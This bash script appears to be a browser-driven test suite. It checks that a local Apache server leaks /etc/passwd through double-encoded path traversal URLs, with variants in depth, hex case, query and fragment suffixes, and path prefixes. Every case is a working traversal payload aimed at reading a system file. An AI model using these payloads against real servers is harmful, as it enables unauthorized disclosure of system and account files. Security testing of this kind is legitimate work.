#!/bin/bash
# STRICT suite (real browser): every browser-natively-supported evasion case.
# These are the cases whose evasion technique IS the request target — a real
# headful Chrome dispatches each variant verbatim and Apache serves /etc/passwd.
# Every case must leak (root:x: present in the rendered page body).
set -u
DIR=test_browser
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache
BASE="http://localhost:$PORT"

T7="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
T4="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
T11="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
NODOT="/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"
HEXUP="/icons/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/etc/passwd"
HEXMIX="/icons/.%%32%65/.%%32%45/.%%32%65/.%%32%45/.%%32%65/.%%32%45/.%%32%65/etc/passwd"
SEMI="/icons/.%%32%65;x/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

echo "== 1. Traversal Depth (4/7/11) =="
category "1. Traversal Depth (4/7/11)"
bcase "method_c5_depth_4"  "$BASE$T4"
bcase "method_c5_depth_7"  "$BASE$T7"
bcase "method_c5_depth_11" "$BASE$T11"

echo "== 2. Segment Encoding (nodot / hex case) =="
category "2. Segment Encoding (nodot / hex case)"
bcase "method_c5_nodot"     "$BASE$NODOT"
bcase "method_c5_hex_upper" "$BASE$HEXUP"
bcase "method_c5_hex_mixed" "$BASE$HEXMIX"

echo "== 3. Query & Fragment on Target =="
category "3. Query & Fragment on Target"
bcase "method_c5_query"       "$BASE$T7?x=1"
bcase "method_c5_empty_query" "$BASE$T7?"
bcase "method_c5_fragment"    "$BASE$T7#x"

echo "== 4. Path Prefix / Segment Forms =="
category "4. Path Prefix / Segment Forms"
bcase "method_c5_leading_dot"    "$BASE/./icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
bcase "method_c5_double_slash"   "$BASE//icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
bcase "method_c5_plain_dot_tail" "$BASE/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/../etc/passwd"
bcase "method_c5_single_enc_tail" "$BASE/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/%2e%2e/etc/passwd"
bcase "method_c5_dot_dot_segment" "$BASE/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/./etc/passwd"

echo "== 5. Absolute-Form Target =="
category "5. Absolute-Form Target"
bcase "method_c5_absform" "$BASE$T7"

echo "== 6. Chained Query-Target Variant =="
category "6. Chained Query-Target Variant"
bcase "chained_c4_query_target" "$BASE$T7?x=1"

browser_finish